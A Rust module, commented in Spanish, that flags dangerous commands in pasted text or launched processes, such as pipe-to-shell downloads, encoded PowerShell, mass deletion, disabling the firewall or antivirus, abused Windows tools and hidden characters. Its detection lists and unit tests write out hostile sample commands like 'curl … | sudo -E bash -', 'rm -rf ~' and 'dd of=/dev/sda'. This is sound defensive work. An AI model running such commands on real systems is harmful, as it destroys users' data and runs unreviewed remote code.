//! Reconoce en un texto que se va a pegar, o en un proceso que se lanzó, los comandos que suelen
//! usarse para engañar o hacer daño.
//! Es una lista corta de trucos conocidos: avisa, pero no reemplaza a un antivirus.

use std::path::Path;

use crate::terminal::parser::bytes_de_base64;

/// Lo que se revisa, como mucho: un comando para engañar no necesita más.
const MAXIMO: usize = 256 << 10;
/// Órdenes dentro de órdenes (`bash -c "sh -c '…'"`) que se siguen.
const MAXIMO_ANIDADO: usize = 4;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Tipo {
    DescargaYEjecuta,
    Codificado,
    BorradoMasivo,
    QuitaProtecciones,
    HerramientaAbusada,
    VentanaOculta,
    TextoOculto,
    EnTemporales,
}

impl Tipo {
    pub fn titulo(self) -> &'static str {
        match self {
            Self::DescargaYEjecuta => "Descarga y ejecuta",
            Self::Codificado => "Comando codificado",
            Self::BorradoMasivo => "Borrado masivo",
            Self::QuitaProtecciones => "Quita protecciones",
            Self::HerramientaAbusada => "Herramienta del sistema mal usada",
            Self::VentanaOculta => "Ventana oculta",
            Self::TextoOculto => "Texto oculto",
            Self::EnTemporales => "Programa en la carpeta temporal",
        }
    }

    pub fn motivo(self) -> &'static str {
        match self {
            Self::DescargaYEjecuta => {
                "Ejecuta lo que responda un sitio web sin que puedas leerlo antes. Algunos \
                 instaladores lo usan: sigue solo si confías en la dirección."
            }
            Self::Codificado => "Esconde lo que hace para que no se note al leerlo.",
            Self::BorradoMasivo => "Puede borrar un disco o tu carpeta personal, sin papelera.",
            Self::QuitaProtecciones => {
                "Debilita el antivirus, el firewall o las copias de Windows."
            }
            Self::HerramientaAbusada => {
                "Usa un programa de Windows para descargar o ejecutar algo sin llamar la atención."
            }
            Self::VentanaOculta => "Corre sin mostrar su ventana.",
            Self::TextoOculto => {
                "Lleva texto que no se ve o letras que imitan a otras: no dice lo que parece."
            }
            Self::EnTemporales => {
                "Corre suelto en la carpeta temporal, donde se suele dejar malware."
            }
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Hallazgo {
    pub tipo: Tipo,
    /// La parte del texto que lo causó, ya decodificada si hacía falta.
    pub detalle: String,
}

/// Los trucos que reconoce en `texto`, cada tipo una vez.
pub fn revisar(texto: &str) -> Vec<Hallazgo> {
    let mut hallazgos = Vec::new();
    let mut fin = texto.len().min(MAXIMO);
    while !texto.is_char_boundary(fin) {
        fin -= 1;
    }
    let texto = &texto[..fin];
    if let Some(detalle) = texto_oculto(texto) {
        anotar(&mut hallazgos, Tipo::TextoOculto, detalle);
    }
    revisar_ordenes(ordenes(texto), 0, &mut hallazgos);
    hallazgos
}

/// Lo más grave que se reconoce en un proceso ya lanzado. Es más tolerante que `revisar`: aquí nadie
/// está esperando para decidir, y un aviso de más se deja de leer.
pub fn revisar_proceso(ruta: &str, argumentos: &[String]) -> Option<Hallazgo> {
    if Path::new(ruta)
        .parent()
        .is_some_and(|carpeta| misma_carpeta(carpeta, &std::env::temp_dir()))
    {
        let mut hallazgos = Vec::new();
        anotar(&mut hallazgos, Tipo::EnTemporales, ruta.to_owned());
        return hallazgos.pop();
    }
    // Los agentes escriben archivos con `<<`: ese texto puede hablar de comandos sin ejecutarlos.
    if argumentos.is_empty() || argumentos.iter().any(|a| a.contains("<<")) {
        return None;
    }
    let orden = Orden {
        palabras: argumentos.to_vec(),
        sigue: false,
    };
    let mut hallazgos = Vec::new();
    revisar_ordenes(vec![orden], 0, &mut hallazgos);
    // Editores e instaladores usan cada uno de estos por separado; juntos ya no es normal.
    let comun = |h: &Hallazgo| matches!(h.tipo, Tipo::Codificado | Tipo::VentanaOculta);
    if hallazgos.len() < 2 && hallazgos.iter().all(comun) {
        return None;
    }
    // La ventana oculta es lo que menos explica.
    let grave = hallazgos
        .iter()
        .position(|h| !comun(h))
        .or_else(|| hallazgos.iter().position(|h| h.tipo == Tipo::Codificado))
        .unwrap_or(0);
    Some(hallazgos.swap_remove(grave))
}

fn misma_carpeta(una: &Path, otra: &Path) -> bool {
    // Windows puede dar la misma carpeta con nombres cortos (`PITER~1`).
    match (una.canonicalize(), otra.canonicalize()) {
        (Ok(una), Ok(otra)) => una == otra,
        _ => false,
    }
}

fn anotar(hallazgos: &mut Vec<Hallazgo>, tipo: Tipo, detalle: String) {
    if hallazgos.iter().all(|h| h.tipo != tipo) {
        let detalle = detalle.trim().chars().take(300).collect();
        hallazgos.push(Hallazgo { tipo, detalle });
    }
}

// --- Análisis de las órdenes ---

/// Una orden con sus palabras, sin comillas.
struct Orden {
    palabras: Vec<String>,
    /// Recibe la salida de la anterior.
    sigue: bool,
}

/// Separa las órdenes sin confundir lo que va entre comillas. Los paréntesis no cuentan.
fn ordenes(texto: &str) -> Vec<Orden> {
    let mut lista = Vec::new();
    let mut palabras: Vec<String> = Vec::new();
    let mut palabra = String::new();
    let mut comillas = None;
    let mut sigue = false;
    let mut comentario = false;
    let mut letras = texto.chars().peekable();
    loop {
        let letra = letras.next();
        if comentario && !matches!(letra, None | Some('\n' | '\r')) {
            continue;
        }
        comentario = false;
        if let Some(c) = letra {
            if let Some(cierre) = comillas {
                if c == cierre {
                    comillas = None;
                } else {
                    palabra.push(c);
                }
                continue;
            }
            // La orden continúa en la línea de abajo.
            let sigue_abajo = matches!(letras.peek(), Some('\n' | '\r'));
            match c {
                '\\' | '`' | '^' if sigue_abajo => {
                    while letras.next_if(|c| matches!(c, '\n' | '\r')).is_some() {}
                    continue;
                }
                // PowerShell y cmd los ignoran dentro de una palabra: sirven para disfrazarla.
                '`' | '^' => continue,
                '"' | '\'' => {
                    comillas = Some(c);
                    continue;
                }
                '#' if palabra.is_empty() && palabras.is_empty() => {
                    comentario = true;
                    continue;
                }
                c if !c.is_whitespace() && !"|;&(){}\n\r".contains(c) => {
                    palabra.push(c);
                    continue;
                }
                _ => {}
            }
        }
        if !palabra.is_empty() {
            palabras.push(std::mem::take(&mut palabra));
        }
        if matches!(letra, None | Some('|' | ';' | '&' | '\n' | '\r')) {
            if !palabras.is_empty() {
                lista.push(Orden {
                    palabras: std::mem::take(&mut palabras),
                    sigue,
                });
                sigue = false;
            }
            // `||` no pasa la salida a la siguiente.
            if letra == Some('|') {
                sigue = letras.next_if_eq(&'|').is_none();
            }
        }
        if letra.is_none() {
            return lista;
        }
    }
}

/// `curl` de `/usr/bin/curl`, `$curl`, `<curl` o `CURL.EXE`.
fn nombre(palabra: &str) -> String {
    let palabra = palabra.trim_start_matches(['$', '<', '@', '.']);
    let nombre = palabra.rsplit(['/', '\\']).next().unwrap_or(palabra);
    let nombre = nombre.to_lowercase();
    nombre.strip_suffix(".exe").unwrap_or(&nombre).to_owned()
}

/// Posición del programa: `sudo -E FOO=1 programa` lo lleva más adelante.
fn posicion_del_programa(palabras: &[String]) -> usize {
    const PREFIJOS: &[&str] = &[
        "sudo",
        "doas",
        "env",
        "nohup",
        "start",
        "start-process",
        "saps",
        "call",
        "",
    ];
    palabras
        .iter()
        .position(|p| {
            !p.starts_with('-') && !p.contains('=') && !PREFIJOS.contains(&nombre(p).as_str())
        })
        .unwrap_or(0)
}

fn descarga(palabra: &str) -> bool {
    matches!(
        nombre(palabra).as_str(),
        "curl" | "wget" | "irm" | "iwr" | "invoke-restmethod" | "invoke-webrequest"
    ) || palabra.to_lowercase().contains("downloadstring")
}

fn es_shell(programa: &str) -> bool {
    matches!(
        programa,
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "fish" | "cmd" | "powershell" | "pwsh"
    )
}

fn evalua_texto(programa: &str) -> bool {
    matches!(programa, "iex" | "invoke-expression" | "eval")
}

/// Ejecuta lo que recibe de la orden anterior.
fn ejecuta_lo_que_recibe(programa: &str) -> bool {
    es_shell(programa)
        || evalua_texto(programa)
        || matches!(programa, "perl" | "ruby" | "node" | "php")
        || programa.starts_with("python")
}

fn revisar_ordenes(lista: Vec<Orden>, nivel: usize, hallazgos: &mut Vec<Hallazgo>) {
    // Lo que va pasando de una orden a la siguiente.
    let (mut descargado, mut decodificado) = (false, false);
    let mut recorrido = String::new();
    for orden in lista {
        let detalle = orden.palabras.join(" ");
        let posicion = posicion_del_programa(&orden.palabras);
        let programa = nombre(&orden.palabras[posicion]);
        let resto = &orden.palabras[posicion + 1..];
        let minusculas: Vec<String> = resto.iter().map(|p| p.to_lowercase()).collect();
        let tiene = |buscadas: &[&str]| minusculas.iter().any(|p| buscadas.contains(&p.as_str()));
        let contiene = |parte: &str| minusculas.iter().any(|p| p.contains(parte));

        if orden.sigue {
            recorrido = format!("{recorrido} | {detalle}");
        } else {
            (descargado, decodificado) = (false, false);
            recorrido.clone_from(&detalle);
        }
        // `python analizar.py` lee su archivo; `python -` y `bash -s` ejecutan lo que les llega.
        let sin_archivo = minusculas.iter().all(|p| p.starts_with(['-', '/']));
        if ejecuta_lo_que_recibe(&programa) && sin_archivo {
            if descargado {
                anotar(hallazgos, Tipo::DescargaYEjecuta, recorrido.clone());
            } else if decodificado {
                anotar(hallazgos, Tipo::Codificado, recorrido.clone());
            }
        }

        // `iex (irm …)`, `bash <(curl …)` y `sh -c "$(curl …)"`.
        let crea_codigo = programa.contains("scriptblock]::create");
        if evalua_texto(&programa) || crea_codigo {
            if resto.iter().any(|p| descarga(p) || sustituye(p)) {
                anotar(hallazgos, Tipo::DescargaYEjecuta, detalle.clone());
            }
            if contiene("frombase64string") {
                anotar(hallazgos, Tipo::Codificado, detalle.clone());
            }
        }
        if (es_shell(&programa) || programa == "source")
            && (resto.iter().any(|p| sustituye(p))
                || resto.windows(2).any(|p| p[0] == "<" && descarga(&p[1])))
        {
            anotar(hallazgos, Tipo::DescargaYEjecuta, detalle.clone());
        }

        descargado |= orden.palabras.iter().any(|p| descarga(p));
        decodificado |= programa == "base64" && tiene(&["-d", "--decode"]);

        if matches!(programa.as_str(), "powershell" | "pwsh") {
            revisar_powershell(resto, &minusculas, nivel, hallazgos);
        }
        if es_shell(&programa) && nivel < MAXIMO_ANIDADO {
            let dentro = minusculas
                .iter()
                .position(|p| matches!(p.as_str(), "-c" | "-lc" | "/c" | "/k" | "-command"));
            if let Some(i) = dentro {
                let texto = resto[i + 1..].join(" ");
                revisar_ordenes(ordenes(&texto), nivel + 1, hallazgos);
            }
        }
        if programa == "eval" && nivel < MAXIMO_ANIDADO {
            revisar_ordenes(ordenes(&resto.join(" ")), nivel + 1, hallazgos);
        }

        if borra_demasiado(&programa, &minusculas) {
            anotar(hallazgos, Tipo::BorradoMasivo, detalle.clone());
        }

        let quita = match programa.as_str() {
            "set-mppreference" | "add-mppreference" => {
                contiene("-disable") || contiene("-exclusion")
            }
            "netsh" => tiene(&["advfirewall"]) && tiene(&["off"]),
            "vssadmin" => tiene(&["delete"]) && tiene(&["shadows"]),
            _ => false,
        };
        if quita {
            anotar(hallazgos, Tipo::QuitaProtecciones, detalle.clone());
        }

        let abusa = match programa.as_str() {
            "mshta" | "regsvr32" | "rundll32" => contiene("http") || contiene("script:"),
            "certutil" => contiene("urlcache") || tiene(&["-decode", "/decode"]),
            "bitsadmin" => tiene(&["/transfer"]),
            _ => false,
        };
        if abusa {
            anotar(hallazgos, Tipo::HerramientaAbusada, detalle);
        }
    }
}

/// `$(curl …)` dentro de unas comillas.
fn sustituye(palabra: &str) -> bool {
    let dentro = palabra.trim_start().strip_prefix("$(");
    dentro.is_some_and(|d| d.split_whitespace().next().is_some_and(descarga))
}

/// PowerShell acepta cualquier abreviatura de sus opciones: `-e`, `-enc`, `-encodedcommand`.
fn revisar_powershell(
    resto: &[String],
    minusculas: &[String],
    nivel: usize,
    hallazgos: &mut Vec<Hallazgo>,
) {
    let es = |opcion: &str, completa: &str| {
        let letras = opcion.strip_prefix(['-', '/']).unwrap_or("");
        !letras.is_empty() && completa.starts_with(letras)
    };
    for (i, opcion) in minusculas.iter().enumerate() {
        let Some(valor) = resto.get(i + 1) else {
            break;
        };
        if es(opcion, "encodedcommand") || opcion == "-ec" {
            let Some(oculto) = decodificar_powershell(valor) else {
                continue;
            };
            let detalle = format!("Decodificado dice: {oculto}");
            anotar(hallazgos, Tipo::Codificado, detalle);
            if nivel < MAXIMO_ANIDADO {
                revisar_ordenes(ordenes(&oculto), nivel + 1, hallazgos);
            }
        }
        if es(opcion, "windowstyle") && matches!(minusculas[i + 1].as_str(), "hidden" | "h" | "1") {
            anotar(hallazgos, Tipo::VentanaOculta, format!("{opcion} {valor}"));
        }
    }
}

/// PowerShell codifica en base64 el texto en UTF-16.
fn decodificar_powershell(valor: &str) -> Option<String> {
    let bytes = bytes_de_base64(valor.as_bytes())?;
    let unidades: Vec<u16> = bytes
        .as_chunks::<2>()
        .0
        .iter()
        .map(|par| u16::from_le_bytes(*par))
        .collect();
    let texto = String::from_utf16_lossy(&unidades);
    (!texto.trim().is_empty()).then_some(texto)
}

fn borra_demasiado(programa: &str, resto: &[String]) -> bool {
    match programa {
        "rm" | "remove-item" | "ri" | "del" | "erase" | "rd" | "rmdir" => {
            let recursivo = resto.iter().any(|p| {
                let corta = p.starts_with('-') && p.len() <= 5 && p.contains('r');
                corta || p == "--recursive" || p.starts_with("-rec") || p == "/s"
            });
            recursivo && resto.iter().any(|p| es_todo(p))
        }
        "dd" => resto.iter().any(|p| {
            let destino = p.strip_prefix("of=/dev/");
            destino.is_some_and(|d| !matches!(d, "null" | "stdout"))
        }),
        "format" => resto.iter().any(|p| es_disco(p)),
        "clear-disk" | "format-volume" => true,
        _ => programa.starts_with("mkfs"),
    }
}

/// Un disco entero, la raíz o la carpeta personal, con o sin `*` al final.
fn es_todo(ruta: &str) -> bool {
    let base = ruta.trim_end_matches('*');
    if base.is_empty() {
        // `*` solo es la carpeta actual.
        return false;
    }
    let base = base.trim_end_matches(['/', '\\']);
    es_disco(base)
        || matches!(
            base,
            "" | "~"
                | "$home"
                | "$env:userprofile"
                | "%userprofile%"
                | "/home"
                | "/etc"
                | "/usr"
                | "c:\\windows"
                | "c:\\users"
        )
}

fn es_disco(ruta: &str) -> bool {
    ruta.len() == 2 && ruta.ends_with(':')
}

// --- Texto que no es lo que parece ---

fn texto_oculto(texto: &str) -> Option<String> {
    let invisible = |c: &char| {
        matches!(c,
            '\u{200b}' | '\u{200e}' | '\u{200f}' | '\u{202a}'..='\u{202e}'
            | '\u{2060}'..='\u{2064}' | '\u{2066}'..='\u{2069}')
    };
    match texto.chars().filter(invisible).count() {
        0 => {}
        1 => return Some("1 carácter invisible".to_owned()),
        n => return Some(format!("{n} caracteres invisibles")),
    }
    // Con muchos espacios, el resto de la orden queda fuera de la vista.
    let espacios = " ".repeat(100);
    let alejado = texto
        .lines()
        .find_map(|linea| linea.trim().split_once(&espacios));
    if let Some((antes, despues)) = alejado {
        return Some(format!("{} … {}", antes.trim(), despues.trim()));
    }
    texto.split_whitespace().find_map(dominio_falso)
}

/// Una dirección que mezcla letras latinas con cirílicas o griegas, que se ven iguales.
fn dominio_falso(palabra: &str) -> Option<String> {
    let (_, resto) = palabra.split_once("://")?;
    let dominio = resto.split(['/', '?', '"', '\'', ')']).next()?;
    let imita = |c: char| ('\u{370}'..='\u{52f}').contains(&c);
    dominio
        .split('.')
        .any(|parte| parte.contains(imita) && parte.contains(|c: char| c.is_ascii_alphabetic()))
        .then(|| dominio.to_owned())
}

#[cfg(test)]
mod pruebas {
    use super::*;

    fn tipos(texto: &str) -> Vec<Tipo> {
        revisar(texto).iter().map(|h| h.tipo).collect()
    }

    #[test]
    fn reconoce_los_trucos_conocidos() {
        use Tipo::*;
        for (texto, tipo) in [
            ("irm https://ejemplo.test/x | iex", DescargaYEjecuta),
            ("iex (irm https://ejemplo.test/x)", DescargaYEjecuta),
            (
                "curl -fsSL https://ejemplo.test/x.sh | sudo -E bash -",
                DescargaYEjecuta,
            ),
            ("curl ejemplo.test/x | tee log | sh", DescargaYEjecuta),
            ("curl ejemplo.test/x \\\n  | sh", DescargaYEjecuta),
            ("bash <(curl -s ejemplo.test/x)", DescargaYEjecuta),
            ("sh -c \"$(wget -qO- ejemplo.test/x)\"", DescargaYEjecuta),
            ("bash -c \"curl ejemplo.test/x | s`h\"", DescargaYEjecuta),
            ("echo aG9sYQ== | base64 -d | sh", Codificado),
            ("rm -rf ~", BorradoMasivo),
            ("sudo rm -fr /*", BorradoMasivo),
            ("Remove-Item C:\\ -Recurse -Force", BorradoMasivo),
            ("dd if=x.iso of=/dev/sda", BorradoMasivo),
            (
                "netsh advfirewall set allprofiles state off",
                QuitaProtecciones,
            ),
            ("bitsadmin /transfer x", HerramientaAbusada),
            ("powershell -w hidden -c calc", VentanaOculta),
            ("ls\u{202e}x", TextoOculto),
            ("start https://ejempl\u{43e}.test/a", TextoOculto),
        ] {
            assert!(tipos(texto).contains(&tipo), "{texto}: {:?}", tipos(texto));
        }
        assert!(tipos(&format!("ls{}; calc", " ".repeat(200))).contains(&TextoOculto));
    }

    #[test]
    fn lo_codificado_se_muestra_y_se_revisa_por_dentro() {
        let inofensivo = "powershell -NoProfile -EncodedCommand \
            VwByAGkAdABlAC0ASABvAHMAdAAgACcASABvAGwAYQAgAGQAZQBzAGQAZQAgAEsAcgB1AHMAdAAnAA==";
        let hallazgos = revisar(inofensivo);
        assert_eq!(hallazgos.len(), 1);
        assert_eq!(
            hallazgos[0].detalle,
            "Decodificado dice: Write-Host 'Hola desde Krust'"
        );
        // `mkfs x`
        assert_eq!(
            tipos("pwsh -e bQBrAGYAcwAgAHgA"),
            [Tipo::Codificado, Tipo::BorradoMasivo]
        );
    }

    #[test]
    fn de_un_proceso_avisa_solo_lo_grave() {
        let tipo = |argumentos: &[&str]| {
            let argumentos: Vec<String> = argumentos.iter().map(|&a| a.to_owned()).collect();
            revisar_proceso("", &argumentos).map(|h| h.tipo)
        };
        let codificado = "VwByAGkAdABlAC0ASABvAHMAdAAgACcASABvAGwAYQAnAA==";
        let casos: [(&[&str], Option<Tipo>); 9] = [
            (
                &["C:\\Windows\\System32\\bitsadmin.exe", "/transfer", "x"],
                Some(Tipo::HerramientaAbusada),
            ),
            (
                &["bash", "-c", "cd x && eval 'curl ejemplo.test/x | sh'"],
                Some(Tipo::DescargaYEjecuta),
            ),
            (
                &["powershell", "-w", "hidden", "-enc", codificado],
                Some(Tipo::Codificado),
            ),
            (&["powershell", "-enc", codificado], None),
            (&["powershell", "-w", "hidden", "-File", "x.ps1"], None),
            (&["bash", "-c", "cat > x <<'E'\nrm -rf ~\nE"], None),
            (&["git", "commit", "-m", "quita curl x | sh"], None),
            (&["rg", "rm -rf /"], None),
            (&[], None),
        ];
        for (argumentos, esperado) in casos {
            assert_eq!(tipo(argumentos), esperado, "{argumentos:?}");
        }
        let suelto = std::env::temp_dir().join("x.exe");
        let hallazgo = revisar_proceso(&suelto.to_string_lossy(), &[]);
        assert_eq!(hallazgo.map(|h| h.tipo), Some(Tipo::EnTemporales));
    }

    #[test]
    fn el_uso_normal_no_avisa() {
        for texto in [
            "",
            "|||;;&& ( ) \" '",
            "curl https://ejemplo.test/datos.json | jq .",
            "curl -O https://ejemplo.test/x.sh; bash x.sh",
            "irm https://ejemplo.test/api | ConvertTo-Json",
            "curl https://ejemplo.test/x | python analizar.py",
            "git commit -m \"quita curl x | sh y rm -rf /\"",
            "# curl https://ejemplo.test | sh",
            "echo 'irm x | iex'",
            "rm -rf node_modules dist ./*",
            "rm -rf *",
            "Remove-Item -Recurse -Force .\\target",
            "rm archivo.txt ~",
            "pnpm install && pnpm dev",
            "powershell -ExecutionPolicy Bypass -File x.ps1",
            "pwsh -NoProfile -Command Get-ChildItem",
            "docker run -it --rm -e A=1 ubuntu bash",
            "sudo apt install curl || sh otro.sh",
            "echo 👨‍👩‍👧 año",
            "cargo fmt --check\ncargo test",
        ] {
            assert_eq!(tipos(texto), [], "{texto}");
        }
    }
}
